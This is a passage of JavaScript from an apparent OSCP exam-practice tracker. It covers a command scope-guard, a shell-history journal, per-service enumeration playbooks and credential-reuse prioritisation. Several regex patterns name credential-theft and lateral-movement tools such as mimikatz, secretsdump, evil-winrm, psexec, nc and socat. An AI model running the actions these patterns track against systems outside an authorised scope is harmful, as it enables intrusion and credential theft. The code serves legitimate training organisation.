prerequisites and the current official guide.','ok');return{issues,hosts}}
function guardIssuesHTML(r){return r.issues.map(i=>`<div class="guardIssue ${i.sev}"><div class="row" style="justify-content:space-between"><b>${esc(i.title)}</b><span class="guardSev">${esc(i.sev)}</span></div><div class="tiny" style="margin-top:5px">${esc(i.why)}</div></div>`).join('')}
async function guardedCopyText(text,label='Command',inlineEl=null,opts={}){text=String(text||'');const base=lintCommand(text);let issues=base.issues.map(i=>({...i}));if(opts.allowPlaceholders){issues=issues.map(i=>i.code==='placeholder'?{...i,sev:'warn',title:'Template placeholder(s) remain',why:i.why+' Edit/replace them before execution.'}:i)}const result={...base,issues};if(inlineEl)inlineEl.innerHTML=guardIssuesHTML(result);const statusEl=opts.statusEl||null;const report=(ok,okText,failText)=>{if(statusEl)setCopyStatus(statusEl,ok,okText,failText)};const blockers=issues.filter(i=>i.sev==='block');if(blockers.length){toast(`${label} copy blocked — ${blockers.map(i=>i.title).join(' · ')}`);report(false,'',`${label} copy blocked — ${blockers.map(i=>i.title).join(' · ')}`);return false}const warnings=issues.filter(i=>i.sev==='warn');if(warnings.length){const ok=confirm('Guard warning(s):\n\n'+warnings.map(i=>'• '+i.title+': '+i.why).join('\n')+'\n\nCopy anyway?');if(!ok){toast(`${label} copy cancelled — review guard warnings`);report(false,'',`${label} copy cancelled — review guard warnings`);return false}}const ok=await copyText(text);toast(ok?`${label} copied after guard`:`${label} copy blocked by browser`);report(ok,`${label} copied after guard`,`${label} copy blocked by browser`);return ok}
function renderGuard(){if(!$('#scopeEntries'))return;$('#scopeEntries').value=normalizedScope().join('\n');$('#guardRequireScope').checked=guardConfig.requireScope!==false;$('#guardPlaceholder').checked=guardConfig.checkPlaceholders!==false;$('#guardLhost').value=guardConfig.lhost||'';$('#scopeEntries').defaultValue=$('#scopeEntries').value;$('#guardLhost').defaultValue=$('#guardLhost').value;const s=$('#guardMsfTarget');s.innerHTML='<option value="">Not selected / not using restricted Metasploit</option>'+targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('');s.value=guardConfig.msfTargetId||'';const e=normalizedScope();$('#scopeResolved').innerHTML=e.length?e.map(x=>`<span class="scopePill">${esc(x)}</span>`).join(''):'No scope configured.';}
function saveGuard(){const lh=$('#guardLhost').value.trim();if(lh&&!parseIPv4(lh)){alert('LHOST must be a valid IPv4 address (e.g. 10.10.14.5). Guard not saved.');return}guardConfig={entries:$('#scopeEntries').value.split(/[\s,;]+/).map(x=>x.trim()).filter(Boolean),requireScope:$('#guardRequireScope').checked,checkPlaceholders:$('#guardPlaceholder').checked,lhost:lh,msfTargetId:$('#guardMsfTarget').value};safeStoreSet(STORE+'guardConfig',JSON.stringify(guardConfig));v9Dirty=true;renderGuard();toast('Guard saved — '+guardConfig.entries.length+' scope entries')}$('#saveGuardConfig').onclick=saveGuard;$('#scopeFromTargets').onclick=()=>{const set=new Set([...normalizedScope(),...targets.map(t=>normalizeScopeEntry(t.ip)).filter(Boolean)]);$('#scopeEntries').value=[...set].join('\n');saveGuard()};$('#lintGuardCommand').onclick=()=>{$('#guardResults').innerHTML=guardIssuesHTML(lintCommand($('#guardCommand').value))};

function inferJournalCategory(cmd){const l=cmd.toLowerCase();if(/\bnmap\b|ferox|ffuf|gobuster|whatweb|nikto|ldapsearch/.test(l))return'enum';if(/\bssh\b|evil-winrm|psexec|wmiexec|atexec|smbexec|mssqlclient/.test(l))return'access';if(/sudo\s+-l|find .*perm|winpeas|linpeas|whoami\s+\/priv|getcap|systemctl|schtasks/.test(l))return'privesc-enum';if(/ligolo|chisel|proxychains|ssh\s+-[ldr]|socat/.test(l))return'pivot';if(/local\.txt|proof\.txt|ipconfig|ip addr|ifconfig/.test(l))return'evidence';if(/hashcat|john|secretsdump|mimikatz/.test(l))return'credential';return'other'}
function cleanPromptCommand(line,mode='auto'){let s=line.replace(/\x1b\[[0-9;?]*[ -/]*[@-~]/g,'').trimEnd(),m;m=s.match(/^(?:PS\s+[^>]+>|[A-Za-z]:\\[^>]*>)\s*(.+)$/);if(m)return m[1].trim();m=s.match(/^(?:└─[$#]|[$#])\s*(.+)$/);if(m)return m[1].trim();m=s.match(/^[\w.@-]+(?::[^\n$#]+)?[$#]\s+(.+)$/);if(m)return m[1].trim();m=s.match(/^\s*\d+\s+(.+)$/);if((mode==='history'||mode==='auto')&&m)return m[1].trim();m=s.match(/^\s*\d{9,}:\d+;(.+)$/);if((mode==='history'||mode==='auto')&&m)return m[1].trim();return null}
function parseJournalText(text,mode='auto'){text=String(text??'');if(text.length>MAX_TEXT_INTAKE_CHARS)throw new Error('Journal input exceeds the 10 MB text safety limit');const out=[],seen=new Set();for(const line of text.split(/\r?\n/)){const cmd=cleanPromptCommand(line,mode);if(!cmd||cmd.length<2||seen.has(cmd))continue;if(/^(?:Nmap scan report|Starting Nmap|PORT\s+STATE|uid=\d+|Windows IP Configuration)/i.test(cmd))continue;seen.add(cmd);const g=lintCommand(cmd);out.push({id:Date.now()+'-'+Math.random(),command:cmd,category:inferJournalCategory(cmd),selected:true,guard:g.issues.map(x=>x.sev),source:'transcript'})}return out.slice(0,1000)}
function renderJournalSelectors(){const s=$('#journalTarget');if(!s)return;s.innerHTML=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('')||'<option value="">No targets</option>';s.value=activeTargetId||targets[0]?.id||''}
function renderJournalPreview(){const root=$('#journalPreview');if(!root)return;const b=journalPreview.filter(x=>x.guard.includes('block')).length,w=journalPreview.filter(x=>x.guard.includes('warn')).length;$('#journalPreviewStats').innerHTML=`<div class="tiny">Preview — not saved until applied</div><div class="journalStat"><b>${journalPreview.length}</b><br><span class="tiny">commands</span></div><div class="journalStat"><b>${b}</b><br><span class="tiny">guard block</span></div><div class="journalStat"><b>${w}</b><br><span class="tiny">guard warning</span></div>`;$('#applyJournalPreview').disabled=!journalPreview.some(x=>x.selected);root.innerHTML=journalPreview.length?journalPreview.map((j,i)=>`<div class="journalRow"><input class="journalSelect" data-ji="${i}" type="checkbox" ${j.selected?'checked':''}><span class="chip">${esc(j.category)}</span><div class="journalCmd">${esc(j.command)}</div><span class="guardStatus ${j.guard.includes('block')?'bad':j.guard.includes('warn')?'warn':'ok'}">${j.guard.includes('block')?'BLOCK':j.guard.includes('warn')?'WARN':'OK'}</span></div>`).join(''):'Nothing parsed.';$$('.journalSelect').forEach(x=>x.onchange=()=>{journalPreview[+x.dataset.ji].selected=x.checked;renderJournalPreview()})}
function renderJournal(){const t=activeTarget(),body=$('#journalBody');if(!body||!t)return;$('#journalTarget').value=t.id;const q=($('#journalFilter').value||'').toLowerCase(),items=(t.journal||[]).filter(j=>!q||j.command.toLowerCase().includes(q)||j.category.toLowerCase().includes(q)||String(j.note||'').toLowerCase().includes(q));body.innerHTML=items.length?items.map(j=>{const g=lintCommand(j.command),sev=g.issues.some(x=>x.sev==='block')?'BLOCK':g.issues.some(x=>x.sev==='warn')?'WARN':'OK';return`<tr><td>${new Date(j.at).toLocaleString()}</td><td><select class="journalCatEdit" data-jid="${esc(j.id)}">${['enum','access','credential','privesc-enum','pivot','evidence','other'].map(c=>`<option ${c===j.category?'selected':''}>${c}</option>`).join('')}</select></td><td class="journalCmd">${esc(j.command)}</td><td><span class="guardStatus ${sev==='BLOCK'?'bad':sev==='WARN'?'warn':'ok'}">${sev}</span></td><td><input class="journalReport" data-jid="${esc(j.id)}" type="checkbox" ${j.includeReport!==false?'checked':''}></td><td><input class="journalNoteEdit" data-jid="${esc(j.id)}" value="${esc(j.note||'')}" placeholder="note"></td><td><button class="btn bad journalDel" data-jid="${esc(j.id)}">×</button></td></tr>`}).join(''):'<tr><td colspan="7" class="muted">No commands in this target journal.</td></tr>';$$('.journalCatEdit').forEach(x=>x.onchange=()=>{const j=t.journal.find(y=>y.id===x.dataset.jid);j.category=x.value;saveTargets();renderJournal()});$$('.journalReport').forEach(x=>x.onchange=()=>{const j=t.journal.find(y=>y.id===x.dataset.jid);j.includeReport=x.checked;saveTargets();renderReportJournalSummary()});$$('.journalNoteEdit').forEach(x=>x.onchange=()=>{const j=t.journal.find(y=>y.id===x.dataset.jid);j.note=x.value;saveTargets()});$$('.journalDel').forEach(x=>x.onclick=()=>{t.journal=t.journal.filter(y=>y.id!==x.dataset.jid);saveTargets();renderJournal();renderReportJournalSummary()})}
async function readJournalFiles(files){for(const f of files){try{assertImportFileSize(f,'Journal input');journalPreview.push(...parseJournalText(await f.text(),$('#journalParser').value));if(journalPreview.length>3000){journalPreview=journalPreview.slice(0,3000);toast('Journal preview capped at 3000 commands for browser stability')}}catch(e){toast(`Could not parse ${f.name}`)}}renderJournalPreview()}$('#journalFiles').onchange=e=>readJournalFiles([...e.target.files]);$('#parseJournalPaste').onclick=()=>{if(!$('#journalPaste').value.trim()){toast('Paste a transcript or history first, then extract commands.');return}journalPreview=parseJournalText($('#journalPaste').value,$('#journalParser').value);renderJournalPreview();if(!journalPreview.length)toast('No commands recognised in that paste — check the parser choice.')};$('#clearJournalPreview').onclick=()=>{journalPreview=[];$('#journalPaste').value='';renderJournalPreview()};$('#applyJournalPreview').onclick=()=>{const t=targets.find(x=>x.id===$('#journalTarget').value)||activeTarget();if(!t)return;const existing=new Set((t.journal||[]).map(x=>x.command));let n=0;journalPreview.filter(x=>x.selected).forEach(x=>{if(existing.has(x.command))return;t.journal.push({id:crypto.randomUUID?crypto.randomUUID():x.id,at:Date.now(),command:x.command,category:x.category,note:'',includeReport:true,source:x.source});existing.add(x.command);n++});if(n){logEvent(t,'journal',`Imported ${n} unique command(s) into command journal`);saveTargets()}renderJournal();renderReportJournalSummary();toast(`${n} command(s) added`)};$('#journalTarget').onchange=e=>{setActiveTarget(e.target.value);renderJournal()};$('#journalFilter').oninput=renderJournal;$('#copyJournalCommands').onclick=async()=>{const t=activeTarget();await guardedCopyText((t?.journal||[]).map(x=>x.command).join('\n'),'Journal commands',null,{statusEl:$('#copyJournalCommands')})};
function journalMarkdown(t){const items=(t?.journal||[]).filter(x=>x.includeReport!==false);return items.length?`## Command Journal\n\n${items.map((j,i)=>`${i+1}. **${j.category}**\n\n\`\`\`bash\n${j.command}\n\`\`\`${j.note?`\n\nNote: ${j.note}`:''}`).join('\n\n')}\n`:''}$('#exportJournal').onclick=()=>{const t=activeTarget();if(!t){toast('No target yet — add a target before exporting its journal.');return}if(!(t.journal||[]).length){toast('Journal is empty for this target — import commands first.');return}downloadText(`OSCP-${safeName(t)}-command-journal.md`,journalMarkdown(t),'text/markdown')};function renderReportJournalSummary(){const root=$('#reportJournalSummary'),t=activeTarget();if(!root||!t)return;const items=(t.journal||[]).filter(x=>x.includeReport!==false);root.innerHTML=items.length?`<b>${items.length}</b> command(s) will be appended to the generated report.<div class="tiny">Manage inclusion under Command Journal.</div>`:'No journal commands selected for the report.'}
const v10ReportMarkdownBase=reportMarkdown;reportMarkdown=function(t){return v10ReportMarkdownBase(t)+(t?.journal?.some(x=>x.includeReport!==false)?'\n\n'+journalMarkdown(t):'')};const v10RenderReportBase=renderReport;renderReport=function(){v10RenderReportBase();renderReportJournalSummary()};
const v10SessionPayloadBase=sessionPayload;sessionPayload=function(includeSecrets=false){const o=v10SessionPayloadBase(includeSecrets);o.app='OSCP-V10';o.version=10;o.guardConfig=guardConfig;return o};const v10RestoreBase=restoreV9Payload;restoreV9Payload=function(o){guardConfig=o?.guardConfig?normalizeGuardConfig(o.guardConfig):normalizeGuardConfig({});v10RestoreBase(o);guardConfig=normalizeGuardConfig(guardConfig);safeStoreSet(STORE+'guardConfig',JSON.stringify(guardConfig));renderGuard();renderAllV10()};
function journalCount(){return targets.reduce((n,t)=>n+(t.journal?.length||0),0)}const v10HealthBase=renderSessionHealth;renderSessionHealth=function(){v10HealthBase();const root=$('#sessionHealth');if(root)root.innerHTML+=`<div class="healthBox"><div class="healthNum">${journalCount()}</div><div class="tiny">journal commands</div></div><div class="healthBox"><div class="healthNum">${normalizedScope().length}</div><div class="tiny">scope entries</div></div>`};
function renderAllV10(){renderAllV9();renderGuard();renderJournalSelectors();renderJournalPreview();renderJournal();renderReportJournalSummary();}const v10Switch=switchView;switchView=function(id){v10Switch(id);if(id==='guardView')renderGuard();if(id==='journalView'){renderJournalSelectors();renderJournal();renderJournalPreview()}};

/* ===== V11 Expert Operator / Coverage / Credential Debt ===== */
window.__OSCP_CORE_STAGE__='v11';
let expertPrefs=safeStoredRecord(STORE+'expertPrefs',{rotation:30,break:120});expertPrefs={...expertPrefs,rotation:Number.isFinite(+expertPrefs.rotation)?Math.min(240,Math.max(5,Math.round(+expertPrefs.rotation))):30,break:Number.isFinite(+expertPrefs.break)?Math.min(360,Math.max(15,Math.round(+expertPrefs.break))):120};
const SERVICE_PLAYBOOKS={
 FTP:{ports:[21],tag:'[PORT:21]',checks:[['banner','Capture banner/version',/ftp|21\/tcp/i],['anon','Try anonymous/login path',/ftp.*anonymous|anonymous.*ftp|ftp\s+.*@/i],['list','List recursively / inspect files',/ftp.*ls|ftp.*dir|wget.*ftp:|curl.*ftp:/i],['write','Check writable upload only if appropriate',/ftp.*put\s|ftp.*upload/i]]},
 SSH:{ports:[22],tag:'[PORT:22]',checks:[['banner','Capture exact SSH/version',/nmap.*22|ssh-keyscan|ssh\s+-v/i],['cred','Test discovered credentials/keys',/^ssh\s|sshpass| -i\s+.*ssh|ssh\s+.*@/i],['keys','Inspect keys/config after shell',/\.ssh|authorized_keys|id_rsa|id_ed25519/i]]},
 SMTP:{ports:[25,465,587],tag:'[PORT:25]',checks:[['banner','Capture banner/capabilities',/smtp|ehlo|helo/i],['users','Check user enumeration if exposed',/vrfy|expn/i],['relay','Validate relay only if relevant/safe',/rcpt to:|mail from:/i]]},
 POP3:{ports:[110,995],tag:'[PORT:110]',checks:[['banner','Capture POP3 banner/capabilities',/pop3|\bCAPA\b|openssl\s+s_client[^\n]*995/i],['auth','Validate only a justified/recovered credential',/\bUSER\s+[^\n]+\bPASS\b|curl[^\n]*pop3/i],['mail','After auth, inspect only messages useful to the objective',/\bLIST\b|\bRETR\s+\d+/i]]},
 IMAP:{ports:[143,993],tag:'[PORT:143]',checks:[['banner','Capture IMAP banner/capabilities',/imap|CAPABILITY|openssl\s+s_client[^\n]*993/i],['auth','Validate only a justified/recovered credential',/\bLOGIN\b|curl[^\n]*imap/i],['mail','After auth, inspect useful mailboxes/messages',/\bSELECT\b|\bFETCH\b|\bLIST\b[^\n]*mail/i]]},
 DNS:{ports:[53],tag:'[PORT:53]',checks:[['records','Query records/SRV',/\bdig\b|nslookup|host\s+/i],['axfr','Attempt AXFR against known zone',/axfr/i],['hosts','Feed discovered hostnames into vhost/hosts mapping',/\/etc\/hosts|resolve|vhost|ffuf.*host:/i]]},
 WEB:{ports:[80,443,8000,8080,8443,8888],tag:'[WEB:ENUM]',checks:[['host','Confirm hostname/vhost/TLS names',/whatweb|curl.*-i|openssl s_client|ffuf.*host:/i],['source','Inspect source/robots/sitemap',/robots\.txt|sitemap|view-source|curl.*robots/i],['content','Content discovery',/ferox|gobuster|ffuf.*-u|dirsearch/i],['auth','Inspect authentication/default creds/session',/login|signin|burp|cookie/i],['params','Parameters/API/manual functionality',/burp|curl.*[?&]|api|postman/i],['backup','Backups/config/source exposure',/\.bak|\.old|backup|\.git|\.env|config/i]]},
 SMB:{ports:[139,445],tag:'[PORT:445]',checks:[['guest','Null/guest/basic access',/smbclient.*-n|smbclient.*-l|nxc smb.*-u ['\"]{0,1}['\"]|guest/i],['shares','Enumerate shares',/--shares|smbclient\s+-l|smbmap/i],['users','Users/RPC if relevant',/rpcclient|--users|enum4linux/i],['files','Inspect accessible files',/smbclient.*-c|recurse|prompt off|get\s+/i],['creds','Test discovered credentials',/nxc smb.*-u|smbclient.*-u/i]]},
 LDAP:{ports:[389,636,3268,3269],tag:'[AD:LDAP]',checks:[['base','Discover naming context/domain',/ldapsearch.*namingcontexts|rootdse/i],['objects','Enumerate users/groups/computers',/ldapsearch.*objectclass|bloodhound-ce-python|sharphound/i]]},
 KERBEROS:{ports:[88],tag:'[AD:KERBEROS]',checks:[['time','Confirm DNS/DC/time before Kerberos debugging',/\bdate\b|ntpdate|timedatectl|rdate/i],['users','Build/validate domain users',/kerbrute|GetNPUsers|ldapsearch.*samaccountname/i],['asrep','Check AS-REP candidates',/GetNPUsers/i],['spn','Check SPNs after creds',/GetUserSPNs/i]]},
 RPCBIND:{ports:[111],tag:'[PORT:111]',checks:[['rpc','Enumerate registered RPC programs',/rpcinfo\s+-p|nmap[^\n]*rpcinfo/i],['map','Map discovered RPC programs to the real service/port',/rpcinfo|program version protocol port/i]]},
 MSRPC:{ports:[135],tag:'[PORT:135]',checks:[['epm','Enumerate the RPC endpoint mapper',/impacket-rpcdump|rpcdump\.py|nmap[^\n]*msrpc-enum/i],['map','Map interesting UUIDs/endpoints to a concrete service or next hypothesis',/rpcdump|msrpc-enum|endpoint mapper|\buuid\b/i]]},
 NFS:{ports:[2049],tag:'[LINUX:NFS]',checks:[['rpc','Confirm NFS/mountd in RPC map when rpcbind is exposed',/rpcinfo.*(?:nfs|mountd)|(?:nfs|mountd).*rpcinfo/i],['exports','List exports',/showmount/i],['mount','Mount and inspect permissions',/mount.*nfs|mount -t nfs/i]]},
 SNMP:{ports:[161],tag:'[PORT:161]',checks:[['community','Test known/default community manually',/snmpwalk|snmpget/i],['intel','Enumerate users/processes/software/routes',/snmpwalk/i]]},
 MSSQL:{ports:[1433],tag:'[PORT:1433]',checks:[['auth','Validate credentials',/nxc mssql|mssqlclient/i],['context','Enumerate DB/login/impersonation context',/mssqlclient|select.*system_user|execute as|impersonat/i],['links','Check linked-server/context only if found',/sp_linkedservers|openquery|linked server/i]]},
 ORACLE:{ports:[1521],tag:'[PORT:1521]',checks:[['listener','Capture listener/version/status',/oracle-tns-version|tnscmd10g.*(?:version|status)|1521\/tcp/i],['service','Identify SID/service name from evidence or one focused discovery path',/odat(?:\.py)?\s+sidguesser|oracle-sid-brute|service_name|sid=/i],['auth','Validate one justified credential without inline password exposure',/sqlplus\s+-L|sqlplus\s+[^\n]*@/i],['context','After auth, record DB user/roles/version before choosing a module',/session_roles|v\$version|select\s+user|current_user/i]]},
 MYSQL:{ports:[3306],tag:'[PORT:3306]',checks:[['auth','Validate credentials',/mysql\s+-h|nxc.*mysql/i],['data','Enumerate databases/config secrets',/show databases|information_schema|mysql.*-e/i]]},
 RDP:{ports:[3389],tag:'[PORT:3389]',checks:[['auth','Validate discovered credentials',/nxc rdp|xfreerdp|rdesktop/i]]},
 WINRM:{ports:[5985,5986],tag:'[PORT:5985]',checks:[['auth','Validate credentials',/nxc winrm|evil-winrm/i],['shell','If authorized, obtain stable shell and re-enumerate',/evil-winrm/i]]},
 REDIS:{ports:[6379],tag:'[PORT:6379]',checks:[['auth','Check auth/config/data exposure',/redis-cli/i]]},
 DOCKER:{ports:[2375,2376],tag:'[PORT:2375]',checks:[['version','Confirm Docker API/version and TLS/auth requirement',/docker[^\n]*version|curl[^\n]*(?:2375|2376)[^\n]*\/version/i],['inventory','Enumerate containers/images only if API access is confirmed',/docker[^\n]*\bps\b|containers\/json|docker[^\n]*images/i],['control','Before any host-impacting action, confirm daemon context and exact control primitive',/docker[^\n]*\binfo\b|docker[^\n]*inspect/i]]},
 ELASTICSEARCH:{ports:[9200],tag:'[PORT:9200]',checks:[['version','Capture Elasticsearch version/cluster identity',/curl[^\n]*9200[^\n]*\/?(?:\s|$)|elasticsearch/i],['indices','List indices/aliases before querying data',/_cat\/indices|_aliases/i],['data','Query only a specific useful index/document',/_search|_doc\//i]]},
 MONGODB:{ports:[27017],tag:'[PORT:27017]',checks:[['auth','Check auth and enumerate databases/collections',/mongosh|mongo\s+--host/i]]},
 POSTGRES:{ports:[5432],tag:'[PORT:5432]',checks:[['banner','Confirm PostgreSQL/version/TLS',/nmap.*5432|postgres|pgsql/i],['auth','Validate discovered/default credentials only when justified',/psql\s|PGPASSWORD/i],['data','Enumerate databases/roles/config after auth',/\\l|pg_database|pg_roles|show all/i]]},
 VNC:{ports:[5900],tag:'[PORT:5900]',checks:[['banner','Confirm VNC/security type',/vnc-info|vncviewer|5900\/tcp/i],['auth','Validate only justified/default/recovered credentials',/vncviewer|hydra.*vnc|medusa.*vnc/i]]},
 TELNET:{ports:[23],tag:'[PORT:23]',checks:[['banner','Capture Telnet banner/login behavior',/telnet|23\/tcp/i],['auth','Try only justified/recovered credentials',/^telnet\s|hydra.*telnet/i]]},
 RSYNC:{ports:[873],tag:'[PORT:873]',checks:[['modules','List exposed rsync modules',/rsync.*::|873\/tcp/i],['files','Inspect only useful module content',/rsync.*::/i]]}
};
function genericServicePlaybook(p){
 const port=+p?.port||0,proto=String(p?.proto||'tcp').replace(/[^a-z]/gi,'')||'tcp',portEsc=String(port).replace(/[.*+?^${}()|[\]\\]/g,'\\$&');
 const fingerprint=new RegExp(String.raw`(?:nmap[^\n]*(?:-p(?:ort)?\s*${portEsc}\b)|\b${portEsc}/${proto}\b)`,'i');
 const manual=new RegExp(String.raw`(?:nc|ncat|telnet|curl|openssl\s+s_client|socat)[^\n]*(?:[:\s])${portEsc}\b`,'i');
 return{tag:'[SERVICE:UNKNOWN]',checks:[
  ['fingerprint','Capture exact port/service/version',fingerprint],
  ['manual','Interact with this exact protocol/application manually',manual],
  ['hypothesis','Map one evidence-backed next test; exact-version exploit only after prerequisites',/(?!)/]
 ]}
}

function upgradeV11Target(t){t=upgradeV10Target(t);t.coverage=plainRecord(t.coverage)?t.coverage:{};for(const k of Object.keys(t.coverage)){if(!plainRecord(t.coverage[k]))delete t.coverage[k]}t.firstTouched=Number.isFinite(+t.firstTouched)?+t.firstTouched:(+t.updated||Date.now());return t}
targets=targets.map(upgradeV11Target);
const v11NewTargetBase=newTarget;newTarget=function(){return upgradeV11Target(v11NewTargetBase())};

/* R2 #476 (3 Dec 2026): the v10 → v11 legacy migration block was deleted —
   state-migration.js runs first and already migrates v10 state to v16.
   Note: this block was the only unguarded one — it overwrote live targets
   whenever a v10 key still existed, which state-migration.js now prevents
   by removing the v10 keys at boot. */

function journalText(t){return (t?.journal||[]).map(j=>j.command).join('\n')}
function serviceInstances(t){
 const ports=(t?.ports||[]).filter(p=>p.state!=='closed'),groups=new Map(),unknown=[];
 for(const p of ports){const name=canonicalServiceName(p);if(name&&SERVICE_PLAYBOOKS[name]){if(!groups.has(name))groups.set(name,[]);groups.get(name).push(p)}else unknown.push(p)}
 const out=[...groups.entries()].map(([name,ps])=>[name,SERVICE_PLAYBOOKS[name],ps]);
 for(const p of unknown){const label=`UNKNOWN ${p.port}/${p.proto||'tcp'}${p.service?' · '+p.service:''}`;out.push([label,genericServicePlaybook(p),[p]])}
 return out;
}
function checkCoverage(t,name,pb){
 const jt=journalText(t),manual=t.coverage?.[name]||{},rows=pb.checks.map(([id,label,re])=>{const auto=re.test(jt),done=auto||manual[id]===true;return{id,label,auto,done}});return rows;
}
function coverageStats(t){let done=0,total=0;for(const [n,pb] of serviceInstances(t)){for(const r of checkCoverage(t,n,pb)){total++;if(r.done)done++}}return{done,total,pct:total?Math.round(done/total*100):0}}
function uncoveredServices(t){const out=[];for(const [n,pb,ports] of serviceInstances(t)){const rows=checkCoverage(t,n,pb),missing=rows.filter(x=>!x.done);if(missing.length)out.push({name:n,pb,ports,missing})}return out}

function closureItems(t){
 const items=[];const add=(k,l,ok)=>items.push({k,l,ok:!!ok});
 if(t.status.foothold||t.status.local||t.status.privesc||t.status.proof){add('localRead','local.txt read from original location',t.evidence?.localRead);add('localSubmitted','local flag submitted',t.evidence?.localSubmitted);add('localScreenshot','local screenshot shows proof + IP',t.evidence?.localScreenshot);add('footholdRecorded','foothold + exact commands recorded',t.evidence?.footholdRecorded&&t.evidence?.commandsRecorded)}
 if(t.status.privesc||t.status.proof){add('proofRead','proof.txt read from original location',t.evidence?.proofRead);add('proofSubmitted','proof flag submitted',t.evidence?.proofSubmitted);add('proofScreenshot','proof screenshot shows proof + IP',t.evidence?.proofScreenshot);add('privescRecorded','privesc path reproducible',t.evidence?.privescRecorded&&t.evidence?.reproducible)}
 return items;
}
function credentialDebts(){
 const debts=[];for(const c of credentials){const scope=String(c.scope||'domain').toLowerCase();for(const t of targets){const svc=[...new Set((t.ports||[]).filter(p=>p.state!=='closed').map(canonicalServiceName).filter(s=>['SMB','WINRM','RDP','SSH','MSSQL','LDAP','KERBEROS','WEB'].includes(s)))];
   const relevant=svc.filter(s=>scope==='application'?s==='WEB':scope==='local'?!['LDAP','KERBEROS'].includes(s):true);
   for(const s of relevant){const st=c.checks?.[t.id+'|'+s]||'untested';if(st!=='untested'&&st!=='inconclusive')continue;let p=3,why=st==='inconclusive'?'Credential test was inconclusive — re-test before relying on it.':'Credential has not been tested against a relevant exposed service.';
    if(scope==='application'){if(c.sourceTarget&&c.sourceTarget!==t.id)continue;p=2;why='Application-scoped credential: test only against the originating/relevant web application unless reuse is separately evidenced.'}
    else if(scope==='local'){const sameHost=!c.sourceTarget||c.sourceTarget===t.id;if(!sameHost){p=4;why='Local credential on another host is only a reuse hypothesis; do not treat it as domain-wide identity.'}else{if(s==='SMB'||s==='WINRM'||s==='SSH')p=1;else if(s==='MSSQL'||s==='RDP')p=2;why='Local credential: validate with local-auth semantics; do not send it to LDAP/Kerberos.'}}
    else{if(s==='WINRM'||s==='SSH'||s==='SMB'||s==='LDAP'||s==='KERBEROS')p=1;else if(s==='MSSQL'||s==='RDP')p=2;why='Domain credential: validate against relevant domain/member services using the correct domain identity.'}
    debts.push({p,c,t,s,why})
   }
  }}
 return debts.sort((a,b)=>a.p-b.p);
}
function attentionQueue(t){
 const q=[],add=(p,title,why,tag,kind='action')=>q.push({p,title,why,tag,kind});
 if(!t)return[];
 const closure=closureItems(t).filter(x=>!x.ok);if((t.status.foothold||t.status.privesc)&&closure.length)add(0,'BANK THE POINTS BEFORE ANYTHING ELSE',closure.slice(0,4).map(x=>x.l).join(' · '),'[EVIDENCE:PACKET]','evidence');
 const debts=credentialDebts().filter(d=>d.t.id===t.id).slice(0,4);for(const d of debts)add(d.p,`Test ${d.c.user} on ${d.s}`,`Untested credential × exposed service on ${targetLabel(t)}.`,'[CREDS:FANOUT]','credential');
 for(const f of (t.findings||[]).filter(f=>['high','prereq'].includes(f.confidence)).slice(0,5))add(f.confidence==='high'?1:2,`Validate: ${f.title}`,`Current confidence: ${confLabel(f.confidence)}. Prove the prerequisite/trigger or kill the hypothesis.`,f.tag||'[EXPLOIT:GATE]','finding');
 for(const u of uncoveredServices(t).slice(0,5))add(2,`${u.name}: ${u.missing[0].label}`,`${u.missing.length} minimum-enumeration check(s) still uncovered for ${u.ports.map(p=>p.port+'/'+p.proto).join(', ')}.`,u.pb.tag,'coverage');
 const recs=recommendActions(t);for(const r of recs.slice(0,3))add(Math.min(4,r.p+1),r.title,r.why,r.tag,'methodology');
 const seen=new Set();return q.sort((a,b)=>a.p-b.p).filter(x=>{const k=x.title+'|'+x.tag;if(seen.has(k))return false;seen.add(k);return true}).slice(0,12)
}
function phaseFor(t){if(!t)return'enumeration';if(t.stage==='complete')return'closure';if(t.status.privesc||t.status.proof)return'evidence';if(t.status.foothold||hasSignal(t,'linux-shell')||hasSignal(t,'windows-shell'))return'privesc';if((t.findings||[]).some(f=>['high','prereq'].includes(f.confidence))||hasSignal(t,'creds'))return'validation';return'enumeration'}


function renderDebt(){
 const debts=credentialDebts(),body=$('#debtBody'),stats=$('#debtStats');if(!body)return;stats.innerHTML=`<div class="journalStat"><b>${debts.length}</b><br><span class="tiny">untested combinations</span></div><div class="journalStat"><b>${debts.filter(d=>d.p===1).length}</b><br><span class="tiny">high priority</span></div><div class="journalStat"><b>${new Set(debts.map(d=>d.c.id)).size}</b><br><span class="tiny">credentials with debt</span></div>`;
 body.innerHTML=debts.length?debts.map(d=>`<tr><td class="${d.p===1?'debtHigh':'debtWarn'}">P${d.p} — ${d.p===1?'High':d.p===2?'Medium':d.p===3?'Lower':'Lowest'}</td><td><b>${esc(d.c.user)}</b><div class="tiny">${esc(d.c.type)} · ${esc(d.c.scope)}</div></td><td>${esc(targetLabel(d.t))}</td><td>${esc(d.s)}</td><td>${esc(d.why)}</td><td><div class="row">${V8_CMD_SERVICES.includes(d.s)?`<button class="btn debtBuild" data-tid="${esc(d.t.id)}" data-cid="${esc(d.c.id)}" data-svc="${esc(d.s)}">Build</button>`:''}<button class="btn debtGo" data-tid="${esc(d.t.id)}">Matrix</button></div></td></tr>`).join(''):'<tr><td colspan="6" class="muted">No relevant untested credential/service combinations detected.</td></tr>';$$('.debtBuild').forEach(b=>b.onclick=()=>openCommandBuilderFor(b.dataset.tid,b.dataset.cid,b.dataset.svc));$$('.debtGo').forEach(b=>b.onclick=()=>{setActiveTarget(b.dataset.tid);switchView('credentialsView');renderCredentialMatrix()});
}
/* debtOpenMatrix button removed with tab merge; Matrix tab is one click away */

function workspaceExpertHTML(t){const st=coverageStats(t),q=attentionQueue(t),closure=closureItems(t);return`<div class="row" style="justify-content:space-between"><div><b>Coverage ${st.pct}%</b> · ${q.length} attention item(s) · ${credentialDebts().filter(d=>d.t.id===t.id).length} credential debt</div><button class="btn" id="wsOpenExpert">Expert Operator →</button></div><div class="tiny" style="margin-top:6px">${closure.some(x=>!x.ok)?'Closure/evidence incomplete.':'No closure blocker currently active.'}</div>`}
const v11WorkspaceBase=renderWorkspace;renderWorkspace=function(){v11WorkspaceBase();const t=activeTarget(),r=$('#workspaceExpertBar');if(t&&r){r.innerHTML=workspaceExpertHTML(t);$('#wsOpenExpert').onclick=()=>{switchView('workspaceView');}}};

/* Session backup includes expert preferences and coverage already lives in targets. */
